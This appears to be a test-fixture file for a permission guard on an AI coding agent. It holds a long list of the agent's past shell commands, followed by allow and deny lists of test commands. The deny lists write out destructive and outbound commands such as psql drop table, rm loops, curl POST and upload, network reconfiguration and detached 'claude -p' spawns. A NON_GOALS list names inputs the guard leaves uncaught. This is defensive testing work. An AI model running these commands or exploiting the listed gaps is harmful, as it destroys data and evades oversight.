    'ls -dt "$TMPDIR"/live-tasklist-* 2>/dev/null | head -3; d=$(ls -dt "$TMPDIR"/live-tasklist-* 2>/dev/null | head -1); [ -n "$d" ] && node -e \' const D=require("better-sqlite3");const db=new D(process.argv[1]+"/live.db",{readonly:true}); for(const t of db.prepare("select name from sqlite_master where type=\\"table\\"").all().map(r=>r.name)){console.log("--",t);for(const r of db.prepare("select * from ',
    'npx tsx --version 2>&1 | head -3; grep -n \'"tsx"\' package.json',
    'L=/tmp/s/961608630428/scratchpad/device/run-real.log; perl -e \'alarm 570; exec @ARGV\' bash -c "until grep -qE \'Syncing files|Flutter run key commands|Error|error:|Could not|failed|No provisioning|Unable to\' $L || ! pgrep -f \'flutter_tools.snapshot run\' >/dev/null; do sleep 8; done"; tail -c 1500 $L',
    "cd /srv/u/.claude && ls -t feedback | head; ls -t docs | head; ls -t logs | head; ls -lt projects | head -12; find ~/Code/appx ~/Code/openspec -maxdepth 5 \\( -name 'errors.yaml' -o -name 'review.md' -o -name 'progress.yaml' -o -name 'bypass*' \\) -not -path '*/node_modules/*' 2>/dev/null | head -30; ls ~/Code/appx",
    "cd /srv/u/Code/appx/appx-frontend && git branch --show-current; git reflog -8 --date=iso | cat; echo ---; git stash show --stat stash@{0} | tail -45; git log -1 --format='%H %cd' stash@{0}",
    'B=$(git merge-base HEAD MERGE_HEAD); for f in $(cat /tmp/s/961608630428/scratchpad/hack_all.txt); do git diff --quiet $B MERGE_HEAD -- $f && n=namUntouched || n=namTouched; git diff --quiet HEAD -- $f && h=wtEqHEAD || h=wtDiffHEAD; git diff --quiet MERGE_HEAD -- $f && m=wtEqNam || m=wtDiffNam; echo "$n $h $m $f"; done 2>&1 | cut -c1-160',
    'C=/tmp/s/961608630428/scratchpad/device/console.log; grep -a "\\] t=.* sync " $C | sed -E \'s/.*t=([0-9]+) sync (.*)/\\1 \\2/\' | cut -c1-80 | head -22; echo; grep -a " frames" $C | sed -E \'s/.*t=([0-9]+) frames.*(zoom=[0-9.]+).*(images=[0-9]+).*/\\1 \\2 \\3/\' | awk \'NR%6==1\' | head -14',
    'grep -rn -i "writeAllowlist\\|WRITE_ALLOWLIST" src tests probes --include=*.ts | grep -v "^tests" | head -40; echo ---; grep -rln -i "writeAllowlist\\|WRITE_ALLOWLIST" tests',
    'grep -rn "AGENT_HUB_DIRECT" --include=*.py --include=*.md --include=*.json --include=*.sh . | cut -c1-260; grep -n "second-opinion\\|exploratory" refs/roles/test/explore.md | head -5 | cut -c1-200; grep -n "Effort per spawn\\|effort" tests 2>/dev/null | head -2; grep -rn "effort-routing" ../../tools/check-ruleset.sh | head -3',
    'grep -rniE "droppedAssignees|assignee" src/ --include=*.ts | grep -v "^src/ai/schema\\|^src/create/executor\\|test" | cut -c1-200 | head -30',
    'cd /tmp/s/050110168482/scratchpad/wt-frontend && grep -rn "features/featx\\|from \'@/features/home" src/app --include=*.ts --include=*.tsx | grep -v "^src/app/router/AppRoutes\\|lazy(" | head; echo ---; head -12 src/app/layout/navItems.ts src/app/layout/shellOf.ts | grep -E "import|==>"; echo ---; grep -rn "featx.css" src | head',
    "curl -sI https://veltrix.vn/ | head -20; echo ---; curl -s https://veltrix.vn/robots.txt | head -20; echo ---; curl -s https://veltrix.vn/sitemap.xml | grep -o '<loc>[^<]*' | head -40",
    'sed -n 1,60p lib/appx-api.ts; echo ---NAV; sed -n 1,50p features/appx/components/appx-nav.tsx; echo ---ACTIONS; sed -n 1,40p features/appx/actions.ts; ls ../docs | head',
    'git status --short | grep -vE "^ M app_host/ios|pubspec|dependency/" ; echo ---; git diff --stat HEAD -- map_module third_party | tail -12; echo ---; git show --stat --format=%h 8523d08 | cat | tail -30; git log --oneline origin/ui/nam..HEAD | cat',
    'grep -n -E "prompt|authorize|create-task-hint|REFUSAL|file|doc" src/bot/dispatch.ts | cut -c1-190 | head -40',
    "S=/tmp/s/050110168482/scratchpad && git status --porcelain | grep -v '^??'; git diff src/features/featx/components/PassDoFeedSection.tsx > $S/feedsection-agent.diff; cat $S/feedsection-agent.diff | head -30; git stash show -p stash@{0} > $S/stash-backup.patch; wc -l $S/stash-backup.patch",
    'cd /tmp/s/050110168482/scratchpad/wt-frontend && sed -n 1,25p src/main.tsx; git diff --stat | tail -1; git diff -U0 -- src/app src/features/home | grep -E "^\\+.*import" | head -20',
    'cd /srv/u/Code/docs/req-2-12 && cat README.md | head -60; echo ----; sed -n 1,80p 08-task-va-timeline.md; echo ----; ls -R ../ba | head -30; ls ../plan | head',
    'pgrep -f "flutter_tools.snapshot build ios" | head -1; pgrep -fl xcodebuild | head -2; tail -c 700 /tmp/s/961608630428/scratchpad/device/build.log; ls /srv/u/Code/orgx-mobile-new/app_host/build/ios/iphonesimulator 2>/dev/null | head',
    "awk '/^## .*[Ww]ave 2/{f=1} /^## .*[Ww]ave 3/{f=0} f' tasks.md",
    'cd /srv/u/Code/agent-hub && grep -rn "AGENT_HUB_SPAWN_CAP\\|AGENT_HUB_DIRECT" README.md plugins/agent-hub/README* plugins/agent-hub/refs/*.md docs 2>/dev/null | cut -c1-200 | head; sed -n 1,12p plugins/agent-hub/refs/roles/reviewer/second-opinion.md | cut -c1-300; grep -n "DIRECT" tests/hooks/test_rules_inject.py | head -5',
    'O=/tmp/s/961608630428/scratchpad/cls.txt; : > $O; for f in $(git diff --name-only HEAD | grep -vE "^(map_module|third_party)/"); do git diff --quiet MERGE_HEAD -- $f && a=sameNam || a=difNam; git diff --quiet HEAD -- $f && b=sameMine || b=difMine; echo "$a $b $f" >> $O; done; grep -c . $O; grep "difNam" $O | head -30',
    "cd ~/Code/agent-hub/plugins/agent-hub && grep -n -i -E 'dependenc|install|environment|new package|lockfile' rules/core.md agents/implement.md refs/roles/implement/*.md hooks/git_guard.py 2>/dev/null | cut -c1-230 | head -40",
    'cd /srv/u/Code/lark-task-bot && grep -n "cooldown\\|timeoutMs\\|unavailable" src/ai/ninerouter.ts | head -30',
    'ls -d ~/fvm ~/flutter ~/development/flutter ~/.fvm ~/.puro /opt/homebrew/Caskroom/flutter /opt/homebrew/share/flutter 2>/dev/null; which fvm puro dart 2>/dev/null; find ~ -maxdepth 4 -name flutter -type f -path "*bin*" 2>/dev/null | head -3; cat /srv/u/Code/orgx-mobile-new/.fvmrc 2>/dev/null; ls -a /srv/u/Code/orgx-mobile-new | grep -iE "fvm|tool-versions|puro"',
    'grep -rnE "serviceAccountConfigured|\\.mode\\b|result\\.note|\\.note\\b" src/features/events | cut -c1-170',
    "sed -n 90,100p src/bot/handlers/tasklist.ts; sed -n 140,160p src/bot/handlers/tasklist.ts; grep -rn 'members' src/lark/standard.ts | head; grep -rn 'botId' src --include=*.ts | head -20",
    'cd /srv/u/.claude/plugins/cache/agent-hub/agent-hub/0.2.17/refs && wc -w final-response.md lanes.md gates.md roles/test/*.md | sort -n | tail -12; echo ---FINAL; sed -n 1,60p final-response.md; echo ---LEVELS; sed -n 1,50p roles/test/levels.md',
    'tail -c 900 /tmp/s/961608630428/scratchpad/device/run-real.log; pgrep -f "flutter_tools.snapshot run" | head -1; cd /srv/u/Code/orgx-mobile-new && git status --short | diff - /tmp/s/961608630428/scratchpad/status-before-device.txt && echo tracked_same',
    'lsof -nP -iTCP:8765 -sTCP:LISTEN | head -3; curl -s http://127.0.0.1:8765/ | head -c 300',
    'cd /srv/u/Code/lark-task-bot && grep -n "answer" src/access/policy.ts tests/policy.test.ts | head',
    'for p in $(find src/app -name page.tsx); do d=$(dirname "$p"); [ -f "$d/loading.tsx" ] || echo "MISS $d"; done',
    'cd /srv/u/Code/orgx-mobile-new && grep -n "^version:" app_host/pubspec.yaml; git tag --list | tail -5; git branch -a 2>/dev/null | grep -iE "2\\.3\\.7|release" | head; git log --all --oneline -i --grep="2\\.3\\.7" | head -5; git fetch --dry-run 2>&1 | head -3',
    'ls; echo ---; ls -d */infra* */*infra* */k8s* */*kube* */deploy* 2>/dev/null | head -30; echo ---; ls ~/.kube 2>/dev/null; echo ---; kubectl config get-contexts 2>&1 | head',
    'gh auth status 2>&1 | head -4; gh repo list --limit 50 2>&1 | grep -i "agent-hub\\|agenthub" ; head -12 .claude-plugin/marketplace.json; grep -rn "github.com" README.md | head -3; cat .git/config | head -20',
    'cd /srv/u/Code/lark-task-bot/openspec/changes/lark-task-bot-v3 && sed -n 1,80p tasks.md | cut -c1-420',
    "cd /tmp/s/050110168482/scratchpad/preview/dist/assets && python3 - <<'E'\nimport glob\nfor f in sorted(glob.glob('*.css')):\n    s=open(f).read()\n    print(f, len(s), 'layer-decl' , s.find('@layer theme'), 'pd-btn', s.find('.pd-btn{'))\nE",
    'cd /srv/u/Code/agent-hub/plugins/agent-hub && grep -rln "testcase\\|test case\\|Test cases\\|by_kind" agents refs templates rules | head -20; echo ===; grep -n "^#" refs/roles/test/cases.md | head -30; echo ===; grep -n -i "test case\\|testcase\\|Test:\\|by_kind\\|## Kinds" agents/brainstorm.md refs/plan-lane.md templates/plan/*.md | cut -c1-240 | head -30',
    'cd /tmp/s/050110168482/scratchpad/wt-frontend && grep -n "@layer\\|^\\.pd-btn\\b\\|\\.pd-btn {\\|\\.pd-btn--primary\\|\\.pd-btn--outline" src/features/featx/styles/featx.css | head -20; grep -n "@layer\\|@import" src/index.css | head -12; git -C . stash list 2>/dev/null | head -1; git log origin/main -1 --format=%h; git diff origin/main --stat -- src/features/featx/styles src/index.css | tail -2',
    'git diff 2bef5ec HEAD -- third_party/maplibre_ios/lib/src/style_controller.dart',
    'cd /srv/u/Code/orgx-backend-nestjs && git status -s && git diff --stat -- src/repository/domain/events/events.db.ts src/repository/domain/events/events.interface.ts | tail -3',
    'grep -n "questions.md\\|review.md" scripts/plan_paths.py scripts/plan-check.py scripts/*.py | cut -c1-200 | head -10; sed -n 30,54p scripts/case-lint.py; sed -n 1,25p templates/plan/tasks-template.md | head -5; ls templates/plan',
    'cd /srv/u/Code/orgx-mobile-new/third_party/maplibre_ios && grep -rn "toNSObject" lib --include=*.dart | grep -v "\\.g\\.dart" | head -12; grep -n "extension.*toNSObject\\|toNSObject()" -r lib/src/*.dart | head -3',
    'cut -c1-200 /tmp/s/050110168482/scratchpad/preview/gate.log',
    'cd /srv/u/Code && find . -maxdepth 3 \\( -name "docker-compose*.y*ml" -o -name "compose*.y*ml" \\) -not -path "*/node_modules/*" 2>/dev/null | head; pgrep -fl "postgres|redis-server" | head -5; ls -a appx/appx-backend | grep -E "^\\.env"',
    'python3 -c "\nprint(open(\'refs/effort-routing.md\').read())" | cut -c1-700',
    'sed -n 20,45p scripts/plan_paths.py; grep -rn "P.QUESTIONS\\|QUESTIONS\\b" scripts/*.py lib 2>/dev/null | grep -v "^scripts/plan_paths.py" | cut -c1-200 | head',
    'cd /srv/u/.claude/scripts/astra-proxy && ls; python3 -c "\nimport json\nd=json.load(open(\'routes.json\'))\nprint(json.dumps(d,indent=1)[:2500])"',
    'C=/tmp/s/961608630428/scratchpad/device/console.log; pgrep -f "devicectl device process launch" | head -1; grep -c MAPPERF $C; grep -a MAPPERF $C | sed -E \'s/\\[MAPPERF\\] t=[0-9]+ //\' | awk \'{print $1}\' | sort | uniq -c | sort -rn | head -25; grep -a -E "photo.download.failed|photo.render.fail|error=true" $C | head -6 | cut -c1-260',
    'grep -nE "^(exit=|step|STEP|[0-9][a-c]? )|FAIL|PASS|OK|created|KEY|Backlog|To do" /tmp/s/934036869532/scratchpad/v3d.log | cut -c1-220 | tail -40',
    'cd /srv/u/Code/appx/openspec/changes/feat-x-medals-flag && awk \'/^## Wave/{w=$0} /^- \\[ \\]/{t=$0; print w" | "t} /Files:/{print "   "substr($0,1,200)}\' tasks.md | head -14; grep -n "^## Wave\\|^- \\[ \\]" ../feat-x-pickup-link/tasks.md | head -3',
    'grep -nE "SHEET|sheet" config.yaml; echo ---; grep -nE "EVENTS_SHEET|GOOGLE_SHEETS|process\\.env|sheetId|sheetRange|serviceAccount" src/business/domain/events/import/event-import.service.ts | head -30; echo ---; grep -n "SHEET" drizzle/0046_add_event_import_settings.sql; git status -s | head',
    'L=/tmp/s/961608630428/scratchpad/device/run-real2.log; pgrep -f "flutter_tools.snapshot run" | head -1; wc -l $L; tail -n 40 $L | cut -c1-260',
    'cd /srv/u/Code/appx/appx-backend && grep -n "type createPassDoListingRequest\\|type passDoListingRequest" -A22 internal/transport/http/pass_do_handler.go | head -40; grep -n "feat-x" internal/transport/http/router.go | head -14',
    'sed -n 45,60p /srv/u/Code/orgx-backend-nestjs/src/business/domain/events/import/city-wards.ts | cut -c1-120',
    'cd /srv/u/Downloads; for n in 56 84 142 155 157 159 162 288; do echo "--- $n"; sed -n "${n}p" 1Hub_Monitoring_v4.3.html | cut -c1-1500; done',
    'cd /srv/u/Code/orgx-mobile-new/map_module/lib/src/presentation/map && grep -n "coverImageUrl\\|_covers\\|_failedCovers\\|isReady\\|shouldRequestPhotos\\|eventPinMinZoom\\|photoPin\\|Photo" page/map_page.dart | head -40; grep -n "shouldRequestPhotos\\|eventPinMinZoom\\|isReady" page/widgets/map_event_layers.dart | head -20',
    'grep -rln "0\\.2\\.16" --include=*.json --include=*.py --include=*.md --include=*.yaml --include=*.tsv . --exclude-dir=.git --exclude-dir=build --exclude-dir=node_modules | head -20',
    'sed -n 238,256p /srv/u/Code/appx/docs/brainstorm/feat-x-ui-redesign/design/DESIGN.md | cut -c1-420',
    "cd ~/Code/agent-hub && grep -n -E 'agents/implement.md|rules/core.md|agents/test.md|roles/test/levels.md|effort-routing' tools/v2-manifest.tsv | cat; grep -n 'PORT' tools/check.py | head -8",
    'grep -rn "HandoverTimeMode.*=\\|HandoverMode" internal/domain/pass_do.go internal/service/pass_do.go | grep -i "all_day\\|specific\\|const" | head -5; grep -n "ALL_DAY\\|SPECIFIC" internal/domain/*.go | head -4',
    "cd /srv/u/.claude/plugins/cache/agent-hub/agent-hub/0.2.17 && sed -n 1,40p hooks/spawn_cap.py; echo ----ROUTE; sed -n 1,50p hooks/route_guard.py; echo ----HOOKS; python3 - <<'E'\nimport json\nh=json.load(open('hooks/hooks.json'))['hooks']\nfor ev,v in h.items():\n    for m in v:\n        for x in m['hooks']: print(ev,m.get('matcher','*'),x['command'].split('/')[-1][:60])\nE",
    'git branch -vv | grep -E "^\\*|main|develop" | head; echo ---; B=$(git merge-base HEAD origin/main 2>/dev/null); echo base=$B; git log --oneline origin/main -8; echo --- new on origin vs merge-base touching map:; git log --oneline --since="3 days ago" --all --not HEAD -- map_module third_party | head -20; echo --- ui/nam; git log --oneline b12feaa..178550f | head',
    "docker context ls | head -4; docker volume ls; docker images --format '{{.Repository}}:{{.Tag}}'; docker ps -a --format '{{.Names}}\\t{{.Status}}'",
    'P=/srv/u/.claude/plugins/cache/agent-hub/agent-hub/0.2.7; wc -l $P/refs/plan-lane.md $P/refs/roles/brainstorm/output.md $P/refs/gates.md $P/refs/lanes.md; (agent-hub --help 2>&1 | head -30 | cut -c1-120)',
    'cd /srv/u/ab-runs/arms/b2/plugins/agent-hub; grep -n "^#" refs/closeout.md refs/gates.md | head -40',
    'echo hello',
    'cd /srv/u/Code/appx/appx-frontend && gh pr checks 88 2>&1 | head -20',
    'cat /srv/u/.claude/plugins/cache/agent-hub/agent-hub-local-services/0.2.14/refs/local-services.md | head -80',
    'D=/srv/u/.claude/plugins/cache/agent-hub/agent-hub-auditor/0.2.9; cat $D/agents/auditor.md; echo =====; cat $D/templates/audit/AUDIT-template.md; echo =====; cat /srv/u/.claude/logs/auditor/orgx-devops-2026-11-29.md | head -60',
    "sed -n '/## L2-direct/,/## L3/p' /srv/u/ab-runs/arms/b4cache/plugins/agent-hub/refs/lanes.md; cat shopdesk/tax.py shopdesk/money.py shopdesk/cart.py openspec/specs/cart/spec.md tests/test_tax.py; git show --stat HEAD",
    'grep -n \'serde_json\\|^tauri =\\|tempfile\' src-tauri/Cargo.toml; grep -rn \'home_dir\\|"HOME"\\|set_var\\|"~/\\|dirs::\' src-tauri/src/claude_config.rs src-tauri/src/cli_guard.rs src-tauri/src/app.rs | grep -v \'^\\S*:\\s*//\' | head; grep -n \'config\\|Config\' src/lib/ipc.ts | head -60',
    'ps -eo pid,etime,command | grep -E "[x]codebuild|[f]lutter.*(build|run)" | cut -c1-200; tail -c 300 /tmp/s/477489260859/scratchpad/build-final.log | cut -c1-160',
    "cd /srv/u/Code/orgx.network_fieldtest; ls docs/changes docs/changes/archive docs/plan docs/specs docs/audits 2>&1 | head -40; ls /srv/u/.claude/plugins/cache/agent-hub-auditor/*/ 2>&1; git log --since='24 hours ago' --oneline | head; git status --short | wc -l; ls docs/specs/README.md 2>&1",
    'cd /srv/u/Code/tool-x && grep -rn "refetchInterval\\|setInterval\\|refetchOnWindowFocus\\|staleTime" src --include=*.ts --include=*.tsx | grep -v test | cut -c1-140 | head -30; grep -rhn "tokio::" src-tauri/src | grep -o "tokio::[a-z_]*" | sort | uniq -c | sort -rn',
    'cd /srv/u/Code/tool-x && git status --short | wc -l && OPENSPEC_TELEMETRY=0 openspec list --json 2>&1 | head -20 && OPENSPEC_TELEMETRY=0 openspec archive tool-x-openspec-reader --yes 2>&1 | tail -15',
    'cd /srv/u/Code/tool-x && sed -n 96,125p src/components/workspace/WorktreeTree.tsx; grep -n "useWorkspaceStore\\|selection" src/components/workspace/WorktreeTree.tsx | head',
    'git status --short && git diff --stat',
    'ps -axo pid,ppid,etime,rss,command | grep -i "chrome\\|chromium" | grep -v grep | grep -v "\\-\\-type=" | awk \'{rss=$4/1024; $4=""; print int(rss)"MB", $0}\' | cut -c1-230; echo; echo "total chrome procs: $(pgrep -fi \'chrome|chromium\' | wc -l)"; echo "total RSS MB: $(ps -axo rss,command | grep -i \'chrome\\|chromium\' | grep -v grep | awk \'{s+=$1} END {print int(s/1024)}\')"',
    'cd /srv/u/ab-runs/worktrees/b4cache/plugins/agent-hub; grep -n -A12 "Bypass record" refs/gates.md | head -40; echo ---; cat templates/adhoc/adhoc-record-template.md; echo ---; grep -n -A25 "End of a run" refs/closeout.md | head -50',
    'grep -n \'"assistant"\\|"text"\\|"stream_event"\\|fn sdk\\|Some("\' /srv/u/Code/tool-x/src-tauri/src/agent/stream.rs | head -40',
    'git show --stat HEAD && ls -R shopdesk tests openspec web && cat shopdesk/*.py openspec/specs/cart/spec.md',
    "cd ~/Code/tool-x/openspec/changes/cm-w1b-bridge && sed -n 46,53p specs/agent-sessions/spec.md; sed -n '/## Wave 4/,/## Wave 5/p' tasks.md",
    'cd /srv/u/Code/orgx-backend-nestjs/src && grep -n "lat\\b\\|lng\\|geocode\\|coords" business/domain/events/import/sheet-row.parser.ts business/domain/events/import/event-merge.ts business/domain/events/import/event-import.service.ts business/domain/events/events.model.ts business/domain/events/event-checklist.ts | head -50',
    'cd /srv/u/Code/agent-hub/plugins; grep -rniE "report" agent-hub/refs/closeout.md agent-hub/refs/final-response.md agent-hub/refs/artifact-layout.md | cut -c1-220 | head -14; echo ---; ls agent-hub-diagrams agent-hub-diagrams/skills; ls agent-hub-diagrams/commands 2>/dev/null | head',
    'git diff -U0 3fc9a6c^ a8eb1c1 -- plugins/agent-hub/agents/implement.md',
    'cd /srv/u/Code/agent-hub && git branch -a -vv 2>&1 | cut -c1-150 | head -20; git log --oneline -3 2>&1 | cut -c1-120',
    'cd /srv/u/Code/orgx-backend-nestjs && f=$(grep -rln "class BulkEventsDto" src); echo $f; sed -n 1,34p $f | cut -c1-170; grep -rln "ApiPropertyOptional()" $(dirname $f) | head',
    'grep -rnE "export default|^export (function|const) (ReviewSection|GitPage|PlansTab)" src/components/workspace/ReviewSection.tsx src/features/git/GitPage.tsx src/features/plans/PlansTab.tsx',
    "git log --oneline -8 origin/demo-autofill; git diff --stat $(git merge-base origin/demo-autofill origin/main) origin/demo-autofill | tail -40; git grep -il autofill origin/demo-autofill -- . ':!docs' | head -40",
    'cd /srv/u/Code/tool-x && ~/.claude/plugins/cache/agent-hub/agent-hub/0.2.9/bin/agent-hub cache find "workspace ui layout dock panel command palette popover single window" 2>&1 | tail -5; cat /tmp/cmgr/chain-w8c-b.out',
    'cd /srv/u/Code/orgx-mobile-new && grep -rn "isToday\\|isOngoing\\|\\.eventOngoing" map_module/lib --include=*.dart | grep -v "event_schedule.dart" | head -6; git -C . diff HEAD~1 --stat -- map_module/lib | tail -1; git log --oneline -1 | cat',
    'git status --short && git diff --stat && git diff shopdesk/report.py',
    "cd ~/Code/tool-x && git log --oneline -5 && git status --short | grep -v '^??'",
    'cd /srv/u/Code/tool-x && sed -n 10,45p src/lib/__tests__/shellLib.test.ts',
    'cd /srv/u/Code/orgx-mobile-new/map_module/lib/src/presentation/map/page && grep -n "layers\\.\\|_MapEventLayersScope\\|onStyleLoaded\\|onMapCreated" map_page.dart | head -20',
    'cd /srv/u/Code/tool-x/openspec/changes/cm-w1b-bridge && cat proposal.md design.md specs/agent-sessions/spec.md; grep -n "1.1" -A8 tasks.md | head -30',
    'ls -R shopdesk web tests openspec && cat shopdesk/*.py && cat openspec/specs/cart/spec.md && cat /srv/u/ab-runs/arms/final/plugins/agent-hub/refs/lanes.md',
    'grep -rn "base_url\\|BASE_URL" src-tauri/src/agent/',
    'ls -R openspec/changes/cm-w7-routing openspec/changes/cm-w1b-bridge 2>&1 | head -40; ls openspec/changes | head -40; sed -n 195,215p docs/brainstorm/tool-x-full-client.yaml; ls /tmp/cmgr/w3/ 2>&1 | head; cat /tmp/cmgr/w3/progress-bs-w7b.yaml 2>&1 | head -40',
]

DROPPED_DENY = [
    ('echo x > $UNSET_DIR/a', 'V2'),
    ('curl -X POST https://example.com', 'V4'),
    ('openspec init', 'V4'),
    ('uniq a src/b', 'V2'),
    ('tree -o src/x', 'V2'),
    ('for f in a b; do rm $f; done', 'V2'),
    ("psql -c 'select 1; drop table t' db", 'V4'),
    ('psql -f x.sql db', 'V4'),
    ("psql -c 'select * into t2 from t' db", 'V4'),
    ("psql -o out.txt -c 'select 1' db", 'V2'),
    ('curl -d a https://x', 'V4'),
    ('curl --data-urlencode a=b https://x', 'V4'),
    ('curl -T f https://x', 'V4'),
    ('curl -sS -X PUT https://x', 'V4'),
    ('npm version patch', 'V3'),
    ('echo y > $S/b', 'V2'),
    ('xcrun simctl io booted screenshot src/a.png', 'V2'),
    ('xcrun simctl spawn booted launchctl remove x', 'V4'),
    ("xcrun simctl spawn booted sh -c 'rm x'", 'V4'),
    ('xcrun devicectl device copy from --device $D --source a.ips --destination src/a.ips', 'V2'),
    ('xcrun devicectl device copy to --device $D --source a --destination /tmp/b', 'V4'),
    ('xcrun xcodebuild -scheme x', 'V5'),
    ('docker exec -i shared-postgres psql -U postgres < mig.sql', 'V4'),
    ('docker exec shared-postgres psql -U postgres -c "copy users to \'/tmp/x\'"', 'V4'),
    ('ipconfig set en0 DHCP', 'V4'),
    ('ifconfig en0 down', 'V4'),
    ('route delete default get', 'V4'),
    ('route add default get', 'V4'),
    ('docker exec db psql -c "select lo_unlink(1)"', 'V4'),
    ('docker exec db psql -c "select lo_import(\'/x\')"', 'V4'),
    ('docker exec db psql -c "select pg_stat_reset()"', 'V4'),
    ('docker exec db psql -c "select pg_terminate_backend(1)"', 'V4'),
    ('docker exec db psql -c "select pg_cancel_backend(1)"', 'V4'),
    ('kubectl --context c exec p -- ls', 'V4'),
    ('gh api x | base64 -d -o src/a', 'V2'),
    ('base64 -i a --output=src/b', 'V2'),
    ('fvm flutter build apk', 'V5'),
    ('for f in a; do rm $f; done', 'V2'),
    ('for f in a; do x=$(rm $f); done', 'V2'),
    ('qlmanage -t -o src a.pdf', 'V2'),
    ('qlmanage -t -o /tmp/x -o src a.pdf', 'V2'),
    ('scutil --set HostName x', 'V4'),
    ('networksetup -setdnsservers Wi-Fi 1.1.1.1', 'V4'),
    ('curl -s -d x https://x', 'V4'),
    ('curl -F a=@f https://x', 'V4'),
    ('curl -X POST -o /dev/null https://x', 'V4'),
    ('cd $X && echo a > out.txt', 'V2'),
    ('cd /tmp/x; cd $HOME/r; echo > f', 'V2'),
    ('cd /tmp/x; cd $D; echo > f', 'V2'),
    ('curl -d a=b https://e.x', 'V4'),
    ('curl -X POST https://e.x', 'V4'),
    ('curl -T f https://e.x', 'V4'),
    ('curl -F a=b https://e.x', 'V4'),
    ('xcrun simctl runtime delete all', 'V4'),
    ('xcrun simctl spawn booted launchctl unload x', 'V4'),
    ('xcrun xctrace record --template x', 'V4'),
    ('xcrun simctl io booted screenshot src/x.png', 'V2'),
    ('xcrun simctl spawn booted sh -c x', 'V4'),
    ('docker context use x', 'V4'),
    ('caffeinate -t 5 rm x', 'V2'),
]

FIX_DENY = [
    ('npx tsx src/migrate.ts', 'V4'),
    ('python3 seed.py', 'V4'),
    ('node db/migrate.js', 'V4'),
    ("sed -i '' 's/a/b/' src/x", 'V2'),
    ("psql -c 'drop table t' db", 'V4'),
    ("psql -c 'insert into t values (1)' db", 'V4'),
    ("psql -d db -c 'update t set a = 1'", 'V4'),
    ("psql -c 'delete from t' db", 'V4'),
    ("psql -c 'alter table t add c int' db", 'V4'),
    ("psql -c 'truncate t' db", 'V4'),
    ('psql db < mig.sql', 'V4'),
    ('pnpm run db:migrate', 'V4'),
    ('npm run db:push', 'V4'),
    ('yarn run db:seed', 'V4'),
    ('pnpm run migrate', 'V4'),
    ('pnpm db:push', 'V4'),
    ('corepack pnpm run db:migrate', 'V4'),
    ('prisma migrate deploy', 'V4'),
    ('npx prisma migrate dev', 'V4'),
    ('prisma db push', 'V4'),
    ('drizzle-kit push', 'V4'),
    ('npx drizzle-kit migrate', 'V4'),
    ('knex migrate:latest', 'V4'),
    ('sequelize db:migrate', 'V4'),
    ('alembic upgrade head', 'V4'),
    ('flyway migrate', 'V4'),
    ("sqlite3 x.db 'delete from t'", 'V4'),
    ('claude plugin validate plugins/agent-hub', 'V5'),
    ('claude plugin install x', 'V4'),
    ('claude plugin uninstall x', 'V4'),
    ('claude plugin marketplace add x', 'V4'),
    ('rm $f', 'V2'),
    ('cd $X && mkdir out', 'V2'),
    ('pnpm version minor', 'V3'),
    ('yarn version --patch', 'V3'),
    ('xcrun swift build', 'V5'),
    ('xcrun swift test', 'V5'),
    ('xcrun simctl io booted recordVideo src/a.mov', 'V2'),
    ('curl -XDELETE https://x', 'V4'),
    ('curl --request PATCH https://x', 'V4'),
    ('curl --form a=b https://x', 'V4'),
    ('wget --post-data=a https://x', 'V4'),
    ('wget --method=PUT https://x', 'V4'),
    ('nohup claude -p hi > /tmp/o.log 2>&1 &', 'V4'),
    ('claude --print hi &', 'V4'),
]

FIX_ALLOW = [
    'node scripts/report.js',
    'cat src/migrate.ts',
    "sed -i '' 's/a/b/' /dev/null",
    "psql -c 'select 1' db",
    "psql -At -c 'select count(*) from t' db",
    'claude plugin list',
    'claude plugin marketplace list',
    'pnpm run db:generate',
    'prisma migrate status',
    'alembic history',
    'flyway info',
    'for f in $TMPDIR/*.log; do rm $f; done',
    'D=$(mktemp -d); cd $D && echo a > out.txt',
    'D=$(mktemp -d); rm -rf $D',
    'S=$TMPDIR/x; echo a > $S/out',
    'npm version',
    'npm --version',
    'xcrun simctl io booted screenshot /tmp/s.png',
    'sed -n "${r}p" f',
    'for r in 1,2 3,4; do sed -n "${r}p" f; done',
    'curl -sS https://x',
    'curl -G --data-urlencode q=1 https://x',
    'kubectl --context c get pods',
    'caffeinate ls',
    "sqlite3 x.db 'select 1'",
    "sqlite3 -readonly x.db 'delete from t'",
    'tree -L 2 src',
    'base64 -i a',
    'ifconfig en0',
    'docker context ls',
    'echo a > $TMPDIR/x',
    'cd $TMPDIR && echo a > out.txt',
    'xcrun xcodebuild -version',
]

CTX_READ_ALLOW = [
    "import subprocess\nprint(subprocess.run(['git', 'status', '--short'], capture_output=True, text=True).stdout)",
    "import subprocess\nprint(subprocess.check_output(['git', '-C', 'src', 'log', '-3']).decode())",
    "import subprocess\nprint(subprocess.run(['ls', '-la']).returncode)",
    "import subprocess\nprint(subprocess.run(['rg', '-n', 'x', 'src'], capture_output=True).stdout)",
    "import subprocess\nprint(subprocess.run(['cat', 'a.txt'], capture_output=True).stdout)",
]

CTX_WRITE_DENY = [
    "import subprocess\nsubprocess.run(['rm', 'x'])",
    "import subprocess\nsubprocess.run(['git', 'commit', '-m', 'x'])",
    'import subprocess\ncmd = input()\nsubprocess.run(cmd)',
    "import subprocess\nsubprocess.run(['git', 'log', '--output=x'])",
    "import subprocess\nsubprocess.run(['git', 'status'])\nsubprocess.run(['rm', 'x'])",
]

# Rows the old allowlist denied that a habit guard does not try to catch: either verdict is acceptable, none is asserted.
NON_GOALS = [
    'node -e \'require("net")\'',
    "bash -c 'ls'",
    'agent-hub review-packet',
    'sed -f script.sed f',
    'awk -f p.awk f',
    'awk \'{"date" | getline x}\' f',
    'git -c core.pager=x log',
    'docker exec db sh -c x',
    'psql db',
    'python3 -c "open(\'a\', m)"',
    'python3 x.py',
    'python3 -c "import subprocess"',
    'python3 -c "import socket"',
    'curl -K cfg https://x',
    "perl -e 'print 1'",
    'xcrun simctl io booted recordVideo /tmp/claude-501/s/abc/scratchpad/a.mov',
    'git fetch --upload-pack=x origin',
    'git ls-remote --upload-pack=x origin',
    "find . -exec sh -c 'echo x' {} \\;",
    'find . -exec ls {}',
    "python3 - <<'E'\np = '/tmp/claude-501/s/abc/scratchpad/a'\nopen(p, 'w').write('x')\nE",
    "python3 - <<'E'\nimport os\nos.unlink('/tmp/claude-501/s/abc/scratchpad/a')\nE",
    "python3 - <<'E'\nimport shutil\nshutil.copy('a', '/tmp/claude-501/s/abc/scratchpad/b')\nE",
    "python3 - <<'E'\nimport json\ngetattr(json, 'x')\nE",
    "python3 - <<'E'\nimport requests\nE",
    'python3 probe.py',
